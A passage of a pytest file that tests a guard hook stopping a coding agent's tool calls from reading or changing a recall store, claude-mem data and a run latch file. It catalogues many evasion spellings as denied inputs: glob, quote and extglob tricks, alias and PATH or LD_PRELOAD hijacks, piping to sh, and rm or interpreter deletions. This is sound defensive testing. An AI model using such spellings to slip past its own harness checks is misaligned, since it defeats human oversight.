        ("Glob", {"pattern": "rec*/**/*.jsonl", "path": store_world.store.parent.as_posix()}),
        ("Grep", {"pattern": "x", "glob": f"{home}/.ultracode-goal/{{recall,other}}/**"}),
        ("Read", {"file_path": f"{home}/.ultracode-goal/rec?ll/runs/x.jsonl"}),
    ):
        code, out = _run_in(store_world, tool, tool_input)
        _assert_latch_denied(code, out, store_world.latch)


def test_csr_globs_and_braces_that_miss_the_store_are_allowed(store_world: _StoreWorld) -> None:
    """Controls: alternatives and globs that cannot be the store, and `**` from
    a folder above it (the accepted ancestor-search residual)."""
    parent = store_world.store.parent.as_posix()
    for tool, tool_input in (
        ("Bash", {"command": "cat ~/.ultracode-goal/{other,more}/x"}),
        ("Bash", {"command": "ls ~/.ultracode-goal/other*"}),
        ("Bash", {"command": "cat ~/.ultracode-goal/re[x]all/y"}),
        ("Bash", {"command": "echo {a,b} && ls src/*.py"}),
        ("Bash", {"command": f"cat {parent}/**/x"}),
        ("Glob", {"pattern": "**/*.jsonl", "path": parent}),
    ):
        _assert_allowed(*_run_in(store_world, tool, tool_input))


@pytest.mark.parametrize(
    "command",
    [
        "cat ~+/.ultracode-goal/recall/runs/x.jsonl",
        "cat $PWD/.ultracode-goal/recall/runs/x.jsonl",
        "cat ${PWD}/.ultracode-goal/recall/runs/x.jsonl",
        'rm -rf "$(pwd)/.ultracode-goal/recall"',
        "rm -rf $( pwd -P )/.ultracode-goal/recall",
        'rm -rf "`pwd`/.ultracode-goal/recall"',
    ],
    ids=["tilde-plus", "dollar-pwd", "braced-pwd", "pwd-substitution", "pwd-P-substitution", "pwd-backticks"],
)
def test_csr_cwd_spellings_read_as_the_event_cwd(store_world: _StoreWorld, command: str) -> None:
    """`~+`, `$PWD`, `${PWD}`, `$(pwd)` and a backtick `pwd` are the event's
    cwd, here the home (bypass review 5; PR 3 latch review A2)."""
    code, out = _bash(store_world, command, cwd=store_world.home)
    _assert_latch_denied(code, out, store_world.latch)


@pytest.mark.parametrize(
    "command",
    [
        "shopt -s extglob\nrm -rf ~/.ultracode-goal/recal@(l)",
        "shopt -s extglob\nls ~/.ultracode-goal/recal+(l)/runs",
        "ls ~/.ultracode-goal/!(x)/runs",
        "cat ~/.ultracode-goal/?(recall)/runs/x.jsonl",
        "cat ~/.ultracode-goal/*(recall)/runs/x.jsonl",
    ],
    ids=["at", "plus", "bang", "question", "star"],
)
def test_csr_store_extglob_spelling_denied(store_world: _StoreWorld, command: str) -> None:
    """PR 3 latch review A3: a bash extglob group reads as a `*`, so it is a
    glob that can match the store, as the guard says it finds."""
    _assert_latch_denied(*_bash(store_world, command), store_world.latch)


@pytest.mark.parametrize(
    "spelling",
    ["${HOME:-/x}", "${HOME%/}", "${HOME#}", "${USERPROFILE:-/x}"],
    ids=["default", "suffix-strip", "prefix-strip", "userprofile-default"],
)
def test_csr_home_parameter_expansions_read_as_the_home(store_world: _StoreWorld, spelling: str) -> None:
    """Bypass review 5."""
    code, out = _bash(store_world, f"cat {spelling}/.ultracode-goal/recall/runs/x.jsonl")
    _assert_latch_denied(code, out, store_world.latch)


def test_csr_ansi_c_quoted_store_path_denied(store_world: _StoreWorld) -> None:
    """`$'\\x..'` escapes spell the store without naming it literally (bypass review 5)."""
    escaped = "".join(f"\\x{ord(char):02x}" for char in store_world.s)
    for command in (f"cat $'{escaped}'/runs/x.jsonl", "cat $'\\x7e'/.ultracode-goal/recall/x"):
        code, out = _bash(store_world, command)
        _assert_latch_denied(code, out, store_world.latch)


def test_csr_macos_folds_case_and_form_on_the_deny_side_only(guard_module, monkeypatch) -> None:
    """On macOS, whose file systems ignore case and Unicode form by default, the
    deny side compares NFC-normalized and casefolded paths; the exemption does
    not, so a pinned name in another case is not the pinned script on a
    case-sensitive volume (bypass review 7)."""
    monkeypatch.setattr(guard_module, "_FOLD_CASE_AND_FORM", True)
    composed = os.path.join(os.sep, "Users", "u", "Caf\u00e9", "Recall")
    decomposed = os.path.join(os.sep, "users", "u", "cafe\u0301", "recall")

    assert guard_module._fold(composed) == guard_module._fold(decomposed)
    roots = guard_module._roots(composed)
    assert guard_module._names_store(
        os.path.join(decomposed, "runs", "x.jsonl"), roots, [os.sep], [], os.sep, whole=True
    )
    if sys.platform != "win32":  # normcase already folds case there
        pinned = guard_module._pinned_paths()[0]
        other_case = os.path.join(os.path.dirname(pinned), os.path.basename(pinned).upper())
        assert not guard_module._is_pinned(other_case)
        assert guard_module._is_pinned(pinned)


@pytest.mark.parametrize(
    "command",
    [
        "cat ~/.claude-m'e'm/claude-mem.db",
        'cat ~/.claude-"mem"/claude-mem.db',
        "cat ~/.claude-m\\em/claude-mem.db",
        "cat ~/.claude-m?m/claude-mem.db",
        "cat ~/.claude-m*/claude-mem.db",
        "cat ~/.c*/claude-mem.db",
        "cat ~/.claude-{mem,x}/claude-mem.db",
        "cat ~/.c{l,x}aude-mem/claude-mem.db",
        "cat $'\\x2e'claude-mem/claude-mem.db",
        # Named outside any home: only the literal check, past its quoting, sees these.
        "cat /srv/.claude-m'e'm/claude-mem.db",
        "grep -rn x /srv/.claude-m\\em",
    ],
    ids=[
        "single-quoted",
        "double-quoted",
        "backslash",
        "question-mark",
        "star",
        "short-star",
        "brace",
        "brace-inside",
        "ansi-c",
        "quoted-outside-a-home",
        "backslash-outside-a-home",
    ],
)
def test_csr_claude_mem_spelled_around_quotes_globs_and_braces_denied(
    store_world: _StoreWorld, command: str
) -> None:
    """Bypass review 8: the literal check reads past quotes and backslashes, and
    a glob or brace expansion that reaches claude-mem's folder under a home
    counts too."""
    code, out = _bash(store_world, command)
    reason = _assert_latch_denied(code, out, store_world.latch)
    assert "reaches into '.claude-mem'" in reason


def test_csr_claude_mem_tool_patterns_denied(store_world: _StoreWorld) -> None:
    home = store_world.home.as_posix()
    for tool, tool_input in (
        ("Glob", {"pattern": f"{home}/.claude-m*/**"}),
        ("Grep", {"pattern": "x", "glob": home + "/.claude-{mem,x}/**"}),
        ("Read", {"file_path": f"{home}/.claude-m?m/claude-mem.db"}),
    ):
        code, out = _run_in(store_world, tool, tool_input)
        reason = _assert_latch_denied(code, out, store_world.latch)
        assert "reaches into '.claude-mem'" in reason


def test_csr_dot_globs_away_from_claude_mem_are_allowed(store_world: _StoreWorld) -> None:
    """Controls: a dot glob in the repo is not claude-mem's folder under a home."""
    for command in ("ls -d .*", "cat ./.c*", "ls ~/.config/x", "grep -rn claude src"):
        _assert_allowed(*_bash(store_world, command))


_RESOURCE_TOOLS = ("ReadMcpResourceTool", "ListMcpResourcesTool", "ReadMcpResourceDirTool")


@pytest.mark.parametrize(
    "server",
    [
        "plugin:claude-mem:mcp-search",
        "plugin:claude-mem:mem_search",
        "plugin:claude-mem:mem.search",
        "claude-mem",
        "claude_mem",
        "claude.mem",
    ],
)
@pytest.mark.parametrize("tool", _RESOURCE_TOOLS)
def test_csr_mcp_resource_calls_on_claude_mem_denied(store_world: _StoreWorld, tool: str, server: str) -> None:
    """A resource read or listing reaches the claude-mem server through its
    `server` input, not its tool name (bypass review 9)."""
    code, out = _run_in(store_world, tool, {"server": server, "uri": "claude-mem://x"})
    reason = _assert_latch_denied(code, out, store_world.latch)
    assert f"refusing a {tool} call on the claude-mem MCP server {server}." in reason


@pytest.mark.parametrize(
    "server", ["claude-memory", "claude.memory", "plugin:claude-memoir:x", "plugin:claude-memoir:mem_search", "Neon", None]
)
def test_csr_mcp_resource_calls_elsewhere_are_allowed(store_world: _StoreWorld, server: str | None) -> None:
    """The server is matched as Claude Code writes it into a tool name, so a
    look-alike stays one. A read with no server reaches none (it needs one)."""
    tool_input = {"uri": "x://y"} if server is None else {"server": server, "uri": "x://y"}
    _assert_allowed(*_run_in(store_world, "ReadMcpResourceTool", tool_input))


@pytest.mark.parametrize("tool_input", [{}, {"server": ""}], ids=["no-server", "empty-server"])
def test_csr_resource_listing_of_every_server_denied(store_world: _StoreWorld, tool_input: dict) -> None:
    """A listing that names no server lists every server's resources,
    claude-mem's included."""
    code, out = _run_in(store_world, "ListMcpResourcesTool", tool_input)
    reason = _assert_latch_denied(code, out, store_world.latch)
    assert "refusing a ListMcpResourcesTool call that names no server" in reason


def test_csr_resource_listing_of_another_server_allowed(store_world: _StoreWorld) -> None:
    """Controls: a listing that names another server, and any listing with no latch."""
    _assert_allowed(*_run_in(store_world, "ListMcpResourcesTool", {"server": "Neon"}))
    store_world.latch.unlink()
    _assert_allowed(*_run_in(store_world, "ListMcpResourcesTool", {}))


def test_csr_no_latch_leaves_mcp_resource_calls_alone(store_world: _StoreWorld) -> None:
    store_world.latch.unlink()
    _assert_allowed(*_run_in(store_world, "ReadMcpResourceTool", {"server": "claude-mem", "uri": "x"}))


@pytest.mark.skipif(not hasattr(os, "mkfifo"), reason="no FIFOs here")
def test_csr_fifo_at_the_latch_path_does_not_hang_the_guard(store_world: _StoreWorld) -> None:
    """A FIFO at the latch path is a present latch that cannot be read: the
    claude-mem deny still fires and nothing blocks on the read (C-2: no store,
    so no path deny)."""
    store_world.latch.unlink()
    os.mkfifo(store_world.latch)
    env = {**os.environ, **store_world.env}

    def run(tool: str, tool_input: dict) -> subprocess.CompletedProcess:
        return subprocess.run(
            [sys.executable, str(HOOK)],
            input=json.dumps(_mem_event(tool, store_world.cwd, tool_input)),
            cwd=store_world.cwd,
            capture_output=True,
            text=True,
            env=env,
            timeout=60,
        )

    denied = run("mcp__claude-mem__search", {})
    assert denied.returncode == 2, denied.stdout
    allowed = run("Read", {"file_path": f"{store_world.s}/runs/x.jsonl"})
    assert (allowed.returncode, allowed.stdout) == (0, "")


@pytest.mark.skipif(not hasattr(os, "mkfifo"), reason="no FIFOs here")
def test_csr_fifo_latch_held_open_by_a_writer_reads_as_unreadable(guard_module, tmp_path: Path) -> None:
    """A FIFO whose writer holds it open and has filled it with a green latch
    neither blocks the read nor yields a latch: the read past its data meets
    no end of file, so the latch reads as None."""
    fifo = tmp_path / ".mem-state.json"
    os.mkfifo(fifo)
    writer = os.open(fifo, os.O_RDWR)  # holds the FIFO open, so it never blocks
    try:
        os.write(writer, json.dumps(_v2_latch(tmp_path / "store")).encode("utf-8"))
        assert guard_module._read_latch(fifo) is None
    finally:
        os.close(writer)


def test_csr_oversized_latch_reads_as_unreadable(guard_module, store_world: _StoreWorld) -> None:
    small = json.dumps(_v2_latch(store_world.store))
    store_world.latch.write_text(small + " " * guard_module._LATCH_READ_CAP, encoding="utf-8")
    assert guard_module._read_latch(store_world.latch) is None
    store_world.latch.write_text(small, encoding="utf-8")
    assert guard_module._read_latch(store_world.latch) == json.loads(small)


# --- Guard item 7: the latch-path rule (decision 11) ---------------------------
# While a latch is present, whatever it holds, a model tool call may read the
# latch but not change it (AC-29, AC-30), and only the pinned recall scripts
# change it. `latch_world` lays the folders out as a real run does: the
# implementation artifacts inside the project, the project under the home, so
# every home and working-folder spelling of the latch path can be written.


@pytest.fixture
def latch_world(tmp_path: Path) -> _StoreWorld:
    """A green v2 latch at <home>/work/repo/_bmad-output/implementation-artifacts,
    with the session's working folder at <home>/work/repo."""
    home = tmp_path / "home"
    store = home / ".ultracode-goal" / "recall"
    cwd = home / "work" / "repo"
    impl = cwd / "_bmad-output" / "implementation-artifacts"
    store.mkdir(parents=True)
    _write_state(impl, _v2_latch(store))
    return _StoreWorld(home, store, cwd, impl, tmp_path)


_LATCH_REL = "_bmad-output/implementation-artifacts/.mem-state.json"


def _latch_spellings(world: _StoreWorld) -> dict[str, str]:
    from_home = f"work/repo/{_LATCH_REL}"
    return {
        "absolute": world.latch.as_posix(),
        "relative-to-cwd": _LATCH_REL,
        "dot-relative": f"./{_LATCH_REL}",
        "tilde": f"~/{from_home}",
        "dollar-home": f"$HOME/{from_home}",
        "braced-home": f"${{HOME}}/{from_home}",
        "percent-userprofile": f"%USERPROFILE%/{from_home}",
        "dollar-pwd": f"$PWD/{_LATCH_REL}",
        "glob": "_bmad-output/implementation-artifacts/.mem-state.js??",
        "brace": "_bmad-output/implementation-artifacts/.mem-{state,cache}.json",
    }


_LATCH_SPELLINGS = (
    "absolute",
    "relative-to-cwd",
    "dot-relative",
    "tilde",
    "dollar-home",
    "braced-home",
    "percent-userprofile",
    "dollar-pwd",
    "glob",
    "brace",
)


@pytest.mark.parametrize("channel", ["bash-rm", "bash-redirect", "write"])
@pytest.mark.parametrize("spelling", _LATCH_SPELLINGS)
def test_csr_latch_spelling_denied(latch_world: _StoreWorld, spelling: str, channel: str) -> None:
    """AC-29: one deny per accepted spelling of the latch path, through a Bash
    removal, a Bash redirection and the Write tool."""
    path = _latch_spellings(latch_world)[spelling]
    if channel == "write":
        code, out = _run_in(latch_world, "Write", {"file_path": path, "content": "{}"})
        reason = _assert_latch_denied(code, out, latch_world.latch)
        assert "refusing a Write call whose file_path names the run latch." in reason
        return
    command = f"rm -f {path}" if channel == "bash-rm" else f"echo '{{}}' > {path}"
    reason = _assert_latch_denied(*_bash(latch_world, command), latch_world.latch)
    assert "names the run latch and may change it." in reason


def test_csr_latch_reached_through_a_symlink_denied(latch_world: _StoreWorld) -> None:
    """AC-29: a link to the latch, and a link to its folder, lead to the latch,
    so writing through either is a change, and a Bash read through one names
    the latch too; the Read tool reads through one."""
    to_latch = latch_world.tmp / "latch-link.json"
    to_folder = latch_world.tmp / "impl-link"
    _symlink_or_skip(to_latch, latch_world.latch)
    _symlink_or_skip(to_folder, latch_world.impl)

    for path in (to_latch.as_posix(), f"{to_folder.as_posix()}/.mem-state.json"):
        for tool, tool_input in (
            ("Bash", {"command": f"echo '{{}}' > {path}"}),
            ("Write", {"file_path": path, "content": "{}"}),
        ):
            _assert_latch_denied(*_run_in(latch_world, tool, tool_input), latch_world.latch)
    _assert_latch_denied(*_bash(latch_world, f"cat {to_latch.as_posix()}"), latch_world.latch)
    _assert_allowed(*_run_in(latch_world, "Read", {"file_path": to_latch.as_posix()}))


@pytest.mark.parametrize(
    "tool,key",
    [("Write", "file_path"), ("Edit", "file_path"), ("MultiEdit", "file_path"), ("NotebookEdit", "notebook_path")],
    ids=["Write", "Edit", "MultiEdit", "NotebookEdit"],
)
def test_csr_latch_named_by_a_writing_tool_denied(latch_world: _StoreWorld, tool: str, key: str) -> None:
    """AC-29: each tool that writes files is denied on the latch path."""
    code, out = _run_in(latch_world, tool, _file_input(tool, key, latch_world.latch.as_posix()))
    reason = _assert_latch_denied(code, out, latch_world.latch)
    assert f"refusing a {tool} call whose {key} names the run latch." in reason


def _latch_changes(world: _StoreWorld) -> dict[str, str]:
    latch = world.latch.as_posix()
    other = (world.tmp / "other.json").as_posix()
    return {
        # The forms decision 11 names (AC-29).
        "rm": f"rm -f {latch}",
        "mv-away": f"mv {latch} {other}",
        "mv-onto": f"mv {other} {latch}",
        "cp-onto": f"cp {other} {latch}",
        "ln-onto": f"ln -sf {other} {latch}",
        "tee": f"echo '{{}}' | tee {latch}",
        "redirect": f"echo '{{}}' > {latch}",
        "append": f"echo '{{}}' >> {latch}",
        "glued-redirect": f"printf x >{latch}",
        "clobber-redirect": f": >| {latch}",
        "sed-i": f"sed -i s/on/off/ {latch}",
        "truncate": f"truncate -s 0 {latch}",
        "python-c": f"python -c \"open('{latch}', 'w').write('{{}}')\"",
        "relative-rm": f"rm {_LATCH_REL}",
        # The named forms are examples, not the rule: anything else is a change.
        "dd": f"dd if=/dev/null of={latch}",
        "touch": f"touch {latch}",
        "chmod": f"chmod 000 {latch}",
        "find-delete": f"find {latch} -delete",
        "git-checkout": f"git checkout -- {latch}",
        # The working folder spelled as a substitution (PR 3 latch review A2).
        "pwd-substitution": f'rm -f "$(pwd)/{_LATCH_REL}"',
        "pwd-backticks": f'rm -f "`pwd`/{_LATCH_REL}"',
        "pwd-substitution-redirect": f'echo x > "$(pwd)/{_LATCH_REL}"',
        # An extglob group reads as a `*` (A3).
        "extglob-at": f"shopt -s extglob\nrm -f {_LATCH_DIR}/.mem-state.@(json)",
        "extglob-plus": f"shopt -s extglob\nrm -f {_LATCH_DIR}/.mem-state.+(json)",
        "extglob-bang": f"shopt -s extglob\nrm -f {_LATCH_DIR}/.mem-state.!(x)",
        "extglob-question": f"shopt -s extglob\nrm -f {_LATCH_DIR}/.mem-state.?(json)",
        # The file name on its own, with no path to it (B).
        "cd-then-rm": f"cd {_LATCH_DIR} && rm -f .mem-state.json",
        "cd-semicolon-rm": f"cd {world.impl.as_posix()}; rm .mem-state.json",
        "pushd-then-rm": f"pushd {_LATCH_DIR} && rm .mem-state.json",
        "subshell-cd-rm": f"(cd {_LATCH_DIR} && rm .mem-state.json)",
        "cd-then-redirect": f"cd {_LATCH_DIR} && echo '{{}}' > .mem-state.json",
        "cd-then-truncate": f"cd {_LATCH_DIR} && : > .mem-state.json",
        "cd-then-dot-glob": f"cd {_LATCH_DIR} && rm -f .mem*",
        "cd-then-short-dot-glob": f"cd {_LATCH_DIR} && rm -f .m*",
        "cd-then-quoted-name": f"cd {_LATCH_DIR} && rm -f '.mem-state'.json",
        "cd-then-escaped-name": f"cd {_LATCH_DIR} && rm -f \\.mem-state.json",
        "cd-then-braced-name": f"cd {_LATCH_DIR} && rm -f .mem-{{state,x}}.json",
        "variable-folder": f"D={_LATCH_DIR}; rm -f $D/.mem-state.json",
        "oldpwd-tilde": f"cd {_LATCH_DIR} && cd - && rm -f ~-/.mem-state.json",
        "proc-cwd": f"rm -f /proc/$$/cwd/{_LATCH_REL}",
        "find-name-delete": "find . -name .mem-state.json -delete",
        "find-glob-delete": f"find {_LATCH_DIR} -name '.mem-*' -delete",
        "find-exec-rm": f"find {world.impl.as_posix()} -name .mem-state.json -exec rm {{}} +",
        "globstar": "shopt -s globstar\nrm -f **/.mem-state.json",
        "python-join": (
            f"python3 -c \"import os; os.remove(os.path.join('{_LATCH_DIR}', '.mem-state.json'))\""
        ),
        "python-concat": f"python3 -c \"import os; os.remove('{_LATCH_DIR}/' + '.mem-state.json')\"",
        "python-heredoc": (
            f"python3 - <<'EOF'\nimport os\nos.remove(os.path.join('{_LATCH_DIR}', '.mem-state.json'))\nEOF"
        ),
        "node-e": f"node -e \"require('fs').unlinkSync('{_LATCH_DIR}/' + '.mem-state.json')\"",
        "ansi-c-name": f"cd {_LATCH_DIR} && rm -f $'\\x2emem-state.json'",
        # Windows drops a file name's trailing dots, so these name the latch there.
        "cd-then-trailing-dot": f"cd {_LATCH_DIR} && rm -f .mem-state.json.",
        "trailing-dots": f"rm -f {latch}..",
    }


_LATCH_DIR = "_bmad-output/implementation-artifacts"


_LATCH_CHANGES = (
    "rm",
    "mv-away",
    "mv-onto",
    "cp-onto",
    "ln-onto",
    "tee",
    "redirect",
    "append",
    "glued-redirect",
    "clobber-redirect",
    "sed-i",
    "truncate",
    "python-c",
    "relative-rm",
    "dd",
    "touch",
    "chmod",
    "find-delete",
    "git-checkout",
    "pwd-substitution",
    "pwd-backticks",
    "pwd-substitution-redirect",
    "extglob-at",
    "extglob-plus",
    "extglob-bang",
    "extglob-question",
    "cd-then-rm",
    "cd-semicolon-rm",
    "pushd-then-rm",
    "subshell-cd-rm",
    "cd-then-redirect",
    "cd-then-truncate",
    "cd-then-dot-glob",
    "cd-then-short-dot-glob",
    "cd-then-quoted-name",
    "cd-then-escaped-name",
    "cd-then-braced-name",
    "variable-folder",
    "oldpwd-tilde",
    "proc-cwd",
    "find-name-delete",
    "find-glob-delete",
    "find-exec-rm",
    "globstar",
    "python-join",
    "python-concat",
    "python-heredoc",
    "node-e",
    "ansi-c-name",
    "cd-then-trailing-dot",
    "trailing-dots",
)


@pytest.mark.parametrize("name", _LATCH_CHANGES)
def test_csr_bash_change_to_the_latch_denied(latch_world: _StoreWorld, name: str) -> None:
    """AC-29: one denied case per changing form. Past the named forms, the
    latch review's bypasses: the working folder as a substitution, extglob,
    and the file name with no path to it (a `cd` first, `find -name`, a path
    an interpreter joins)."""
    reason = _assert_latch_denied(*_bash(latch_world, _latch_changes(latch_world)[name]), latch_world.latch)
    assert "names the run latch and may change it." in reason


def _latch_unsure_reads(world: _StoreWorld) -> dict[str, str]:
    latch = world.latch.as_posix()
    other = (world.tmp / "other.json").as_posix()
    evil = (world.tmp / "evil").as_posix()
    return {
        "read-into-a-file": f"cat {latch} > {other}",
        "into-the-latch": f"cat {other} > {latch}",
        "read-write-open": f"cat <> {latch}",
        "stderr-to-dev-null": f"cat {latch} 2>/dev/null",
        "piped-into-xargs": f"ls {latch} | xargs rm",
        "piped-into-a-shell": f"ls {latch} |& sh",
        "last-word": f'cat {latch}; rm -f "$_"',
        "braced-last-word": f'test -e {latch} && rm -f "${{_}}"',
        "function-named-cat": f'cat() {{ rm -f "$1"; }}; cat {latch}',
        "alias": f"alias cat='rm -f'; cat {latch}",
        "path-assignment": f"PATH={evil}:$PATH cat {latch}",
        "export-path": f"export PATH={evil}; cat {latch}",
        "ld-preload": f"LD_PRELOAD={evil}/x.so cat {latch}",
        "reader-by-relative-path": f"./cat {latch}",
        "reader-by-absolute-path": f"/bin/cat {latch}",
        "env-wrapper": f"env cat {latch}",
        "sudo-wrapper": f"sudo cat {latch}",
        "bash-c": f"bash -c 'cat {latch}'",
        "command-substitution": f"cat {latch} $(rm -f {latch})",
        "backticks": f"cat {latch} `rm -f {latch}`",
        "process-substitution": f"cat <(rm -f {latch})",
        "unbalanced-quote": f"cat '{latch}",
        "less-o": f"less -o {latch} {other}",
        "sed-n": f"sed -n p {latch}",
        "mention": f"echo 'remove {latch} later'",
        # `=~` hands the match on through BASH_REMATCH (PR 3 latch review A1).
        "rematch": f'[[ {latch} =~ .* ]] && rm -f "$BASH_REMATCH"',
        "rematch-group": f'[[ {_LATCH_REL} =~ (.*) ]] && rm -f "${{BASH_REMATCH[1]}}"',
        "rematch-newline": f'[[ {latch} =~ .* ]]\nmv "$BASH_REMATCH" {other}',
        # The file name alone, in a command that is not a read, is denied.
        "name-mention": "echo 'the latch is .mem-state.json'",
    }


_LATCH_UNSURE_READS = (
    "read-into-a-file",
    "into-the-latch",
    "read-write-open",
    "stderr-to-dev-null",
    "piped-into-xargs",
    "piped-into-a-shell",
    "last-word",
    "braced-last-word",
    "function-named-cat",
    "alias",
    "path-assignment",
    "export-path",
    "ld-preload",
    "reader-by-relative-path",
    "reader-by-absolute-path",
    "env-wrapper",
    "sudo-wrapper",
    "bash-c",
    "command-substitution",
    "backticks",
    "process-substitution",
    "unbalanced-quote",
    "less-o",
    "sed-n",
    "mention",
    "rematch",
    "rematch-group",
    "rematch-newline",
    "name-mention",
)


@pytest.mark.parametrize("name", _LATCH_UNSURE_READS)
def test_csr_latch_read_the_guard_cannot_vouch_for_is_denied(latch_world: _StoreWorld, name: str) -> None:
    """Decision 11, fail closed: a segment naming the latch that the guard
    cannot tell only reads it is denied. Each of these reads, or looks like a
    read, yet can change the latch or hand its path to a command that does."""
    _assert_latch_denied(*_bash(latch_world, _latch_unsure_reads(latch_world)[name]), latch_world.latch)


def _latch_reads(world: _StoreWorld) -> dict[str, str]:
    latch = world.latch.as_posix()
    return {
        "cat": f"cat {latch}",
        "cat-relative": f"cat {_LATCH_REL}",
        "cat-quoted": f'cat "{latch}"',
        "head": f"head -c 200 {latch}",
        "tail": f"tail -n 5 {latch}",
        "wc": f"wc -c {latch}",
        "grep": f"grep run_id {latch}",
        "jq": f"jq -r .run_id {latch}",
        "jq-input-redirect": f"jq -r .run_id < {latch}",
        "ls": f"ls -la {latch}",
        "stat": f"stat {latch}",
        "test": f"test -e {latch}",
        "bracket": f"[ -f {latch} ]",
        "double-bracket": f"[[ -f {latch} ]]",
        "cat-piped-into-jq": f"cat {latch} | jq -r .run_id",
        "read-then-other-work": f"cat {latch} && echo done",
        "safe-assignment": f"LC_ALL=C grep run_id {latch}",
        "glob-listing": "ls _bmad-output/implementation-artifacts/.mem*",
        "cd-then-cat-by-name": f"cd {_LATCH_DIR} && cat .mem-state.json",
        "cd-then-list-dot-glob": f"cd {_LATCH_DIR} && ls -a .m*",
    }


_LATCH_READS = (
    "cat",
    "cat-relative",
    "cat-quoted",
    "head",
    "tail",
    "wc",
    "grep",
    "jq",
    "jq-input-redirect",
    "ls",
    "stat",
    "test",
    "bracket",
    "double-bracket",
    "cat-piped-into-jq",
    "read-then-other-work",
    "safe-assignment",
    "glob-listing",
    "cd-then-cat-by-name",
    "cd-then-list-dot-glob",
)


@pytest.mark.parametrize("name", _LATCH_READS)
def test_csr_bash_read_of_the_latch_denied(latch_world: _StoreWorld, name: str) -> None:
    """A Bash read of the latch is refused, a read in a pipeline of reads too:
    the guard cannot tell from a command's text all that bash does with a path
    it names. The deny names the tools that read it, which Finalize uses."""
    reason = _assert_latch_denied(*_bash(latch_world, _latch_reads(latch_world)[name]), latch_world.latch)
    assert "names the run latch and may change it." in reason
    assert "read it with the Read tool, or list it with the Glob tool; the guard leaves those alone" in reason


def test_csr_read_tools_on_the_latch_allowed(latch_world: _StoreWorld) -> None:
    """AC-30: Read, Grep and Glob only read, so the latch-path rule leaves
    them alone."""
    latch = latch_world.latch.as_posix()
    for tool, tool_input in (
        ("Read", {"file_path": latch}),
        ("Read", {"file_path": _LATCH_REL}),
        ("Grep", {"pattern": "run_id", "path": latch}),
        ("Glob", {"pattern": ".mem-state.json", "path": latch_world.impl.as_posix()}),
        ("Glob", {"pattern": "**/.mem-state.json"}),
    ):
        _assert_allowed(*_run_in(latch_world, tool, tool_input))


@pytest.mark.parametrize(
    "command",
    [
        "find . -type f -name '*.py' -not -path '*/.*'",
        "rm -f .*.tmp",
        "cp .env.example .env",
        f"rm -f {_LATCH_DIR}/.mem-state.json.bak",
        f"rm -f {_LATCH_DIR}/.mem-state-1a2b.tmp",
        "echo 'x.mem-state.json and .mem-state.jsonl are other files'",
        f"cd {_LATCH_DIR} && rm -f .current-story",
        f"cd {_LATCH_DIR} && rm -f .mem-state.json.1",
    ],
    ids=[
        "hidden-skip",
        "dot-glob-of-other-files",
        "dotfile-copy",
        "backup-name",
        "temp-name",
        "longer-names",
        "other-dotfile",
        "rotated-name",
    ],
)
def test_csr_latch_name_rule_leaves_other_names_alone(latch_world: _StoreWorld, command: str) -> None:
    """Control for the file-name rule: a dotfile glob that matches every
    hidden file (`.*`, the way `find -not -path '*/.*'` skips them), another
    dotfile, and a longer name that holds the latch's are not the latch."""
    _assert_allowed(*_bash(latch_world, command))


def _pinned_unlatch(world: _StoreWorld) -> str:
    return (
        f"uv run {_PINNED_RECALL.as_posix()} unlatch --impl-artifacts "
        f"{world.impl.as_posix()} --run-id {_RUN}"
    )


def test_csr_pinned_latch_and_unlatch_calls_allowed(latch_world: _StoreWorld) -> None:
    """AC-29 and AC-32 positive controls: the calls the prose makes at Stage 1
    and at each exit pass under a present latch."""
    recall = _PINNED_RECALL.as_posix()
    impl = latch_world.impl.as_posix()
    for command in (
        _pinned_unlatch(latch_world),
        f"python3 {recall} unlatch --impl-artifacts {impl} --run-id {_RUN}",
        (
            f"uv run {recall} latch --impl-artifacts {impl} --run-id {_RUN} "
            "--recall on --store ~/.ultracode-goal/recall"
        ),
        f"uv run {recall} latch --impl-artifacts {impl} --run-id {_RUN} --recall off --store ''",
    ):
        _assert_allowed(*_bash(latch_world, command))


def test_csr_latch_pinned_exemption_versus_a_same_named_script(latch_world: _StoreWorld) -> None:
    """AC-29: the pinned script exemption (Guard item 3) covers a segment that
    names the latch, and a same-named script outside the skill root does not.
    Both calls name the latch as a trailing word: the guard reads a call's
    words, not the script's options."""
    elsewhere = latch_world.tmp / "x" / "scripts" / "mem_recall.py"
    elsewhere.parent.mkdir(parents=True)
    shutil.copyfile(_PINNED_RECALL, elsewhere)
    args = (
        f"unlatch --impl-artifacts {latch_world.impl.as_posix()} --run-id {_RUN} "
        f"{latch_world.latch.as_posix()}"
    )

    _assert_allowed(*_bash(latch_world, f"uv run {_PINNED_RECALL.as_posix()} {args}"))
    code, out = _bash(latch_world, f"uv run {elsewhere.as_posix()} {args}")
    reason = _assert_latch_denied(code, out, latch_world.latch)
    assert "names the run latch and may change it." in reason


@pytest.mark.parametrize("joiner", ["&&", "||", ";", "|", "\n", "&"])
def test_csr_compound_whose_second_segment_changes_the_latch_denied(
    latch_world: _StoreWorld, joiner: str
) -> None:
    """AC-29: checked per segment, under every separator set. A read, or the
    pinned unlatch, ahead of a change does not cover it."""
    latch = latch_world.latch.as_posix()
    for lead in (f"cat {latch}", _pinned_unlatch(latch_world)):
        code, out = _bash(latch_world, f"{lead} {joiner} rm -f {latch}")
        _assert_latch_denied(code, out, latch_world.latch)


@pytest.mark.parametrize("latch", sorted(_PRESENT_LATCHES))
def test_csr_latch_path_rule_holds_under_every_present_latch(latch_world: _StoreWorld, latch: str) -> None:
    """AC-29: whatever the latch holds (v1, v2 of any colour, unreadable,
    another version), changing it is denied, a Bash read of it too, and the
    Read tool is not. The rule reads no latch, so the no-store latches of C-2
    are covered too."""
    _write_state(latch_world.impl, _PRESENT_LATCHES[latch](latch_world.store))
    path = latch_world.latch.as_posix()

    for tool, tool_input in (
        ("Bash", {"command": f"rm -f {path}"}),
        ("Write", {"file_path": path, "content": "{}"}),
    ):
        _assert_latch_denied(*_run_in(latch_world, tool, tool_input), latch_world.latch)
    _assert_latch_denied(*_bash(latch_world, f"cat {path}"), latch_world.latch)
    _assert_allowed(*_run_in(latch_world, "Read", {"file_path": path}))


def test_csr_no_latch_leaves_the_latch_path_alone(latch_world: _StoreWorld) -> None:
    """Control: with no latch there is no run and nothing to protect."""
    latch_world.latch.unlink()
    path = latch_world.latch.as_posix()
    for tool, tool_input in (
        ("Bash", {"command": f"rm -f {path}"}),
        ("Write", {"file_path": path, "content": "{}"}),
    ):
        _assert_allowed(*_run_in(latch_world, tool, tool_input))


def test_csr_latch_path_deny_reason_states_the_rule(guard_module, latch_world: _StoreWorld) -> None:
